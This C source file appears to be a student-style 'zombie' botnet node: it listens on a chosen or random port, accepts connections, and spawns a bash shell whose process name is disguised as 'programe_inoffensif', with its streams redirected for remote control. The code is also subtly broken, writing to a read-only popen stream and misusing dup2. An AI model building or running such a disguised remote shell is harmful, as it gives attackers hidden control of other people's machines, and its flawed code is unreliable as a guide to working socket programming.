#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/in.h>

#include "utils_v2.h"
#include "header.h"

#define BACKLOG 5
#define BUFFER_SIZE 1024

volatile sig_atomic_t end = 0;

void endServerHandler(int sig){
    end =1 ;
}

// Init the socket server
int initSocketServer(int port_number) {
    int  server_fd = ssocket();
    sbind(port_number , server_fd);

    // Listen for incoming connections
    slisten(server_fd, BACKLOG) ;

    printf("zombie tourne sur %d\n", port_number);

    return server_fd;
}

// Get the port number based on the command-line arguments or a random port
int get_port_number(int argc, char *argv[]) {
    int port_number;

    // If a port number is specified as a command-line argument, use that port
    if (argc > 1) {
        port_number = atoi(argv[1]);
    }
    
    // Otherwise, select a random port from the list of 10 ports
    else {
        int index = randomIntBetween(0, PORTS_COUNT-1);
        port_number = PORTS[index];
    }

    return port_number;
}

int main(int argc, char *argv[]) {
    int server_fd,  port_number;
    int opt = 1;
    char buffer[BUFFER_SIZE] = {0};

    // Get the port number based on the command-line arguments or a random port
    port_number = get_port_number(argc, argv);
    server_fd = initSocketServer(port_number);   

    // Set the socket options
    if (setsockopt(server_fd, SOL_SOCKET, SO_REUSEADDR | SO_REUSEPORT, &opt, sizeof(opt))) {
        perror("setsockopt failed");
        exit(EXIT_FAILURE);
    }

    // Accept incoming connections and process data
    while (1) {
        int new_socket = accept(server_fd, NULL, NULL);

        // Receive data from the client
        sread(new_socket, buffer, BUFFER_SIZE);

        printf("Received message: %s\n", buffer);

        // Send a response to the client
        char* response = "Message received!";
        send(new_socket, response, strlen(response), 0);

        close(new_socket);
        
        
        // Launch a bash shell

       FILE* shell = popen("exec -a programe_inoffensif bash","r");
       if(shell == NULL){
           perror("Failed to launch the shell");
           exit(EXIT_FAILURE);
       }

       // Connect the input ,output, and error streams of the shell to the controller program

       dup2(fileno(shell),STDIN_FILENO); // Replace the shell's standrd input
       dup2(fileno(shell),STDOUT_FILENO); // Replace the shell's standrd stdout
       dup2(fileno(shell),STDERR_FILENO); // Replace the shell's standrd error

       //Exampel for usage:

       char command [256];

       fgets(command, sizeof(command),stdin);

       fprintf(shell, "%s",command);
       fflush(shell);

       while(fgets(buffer,BUFFER_SIZE,shell) != NULL)
       {
           printf("Shell output: %s",buffer);
       }

      // close the shell
       pclose(shell);
    }

    return 0;
}
